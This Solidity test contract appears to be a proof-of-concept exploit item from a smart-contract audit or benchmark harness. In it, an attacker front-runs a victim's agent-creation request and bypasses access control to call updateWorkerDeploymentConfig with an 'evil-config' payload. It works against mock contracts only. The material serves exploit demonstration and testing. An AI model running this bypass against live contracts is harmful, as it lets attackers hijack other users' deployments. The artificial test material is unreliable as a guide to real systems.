// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_542_L10_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant ATTACKER = address(0xBAD);
    bytes32 constant PROJECT_ID = bytes32(uint256(1));
    string constant BASE64 = "base64proposal";
    string constant SERVER_URL = "https://server";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _victim(VICTIM);
        _attacker(ATTACKER);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        vm.prank(VICTIM);
        bytes32 requestID = blueprint.createAgentWithToken(
            PROJECT_ID, BASE64, address(0), SERVER_URL, address(mockToken)
        );

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(PROJECT_ID, requestID);

        bytes memory data = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken), PROJECT_ID, requestID, "evil-config"
        );
        vm.prank(ATTACKER);
        bool ok = _bypass("attackerUpdatesConfig", address(blueprint), data);
        assertTrue(ok, "config update bypass failed");
    }
}
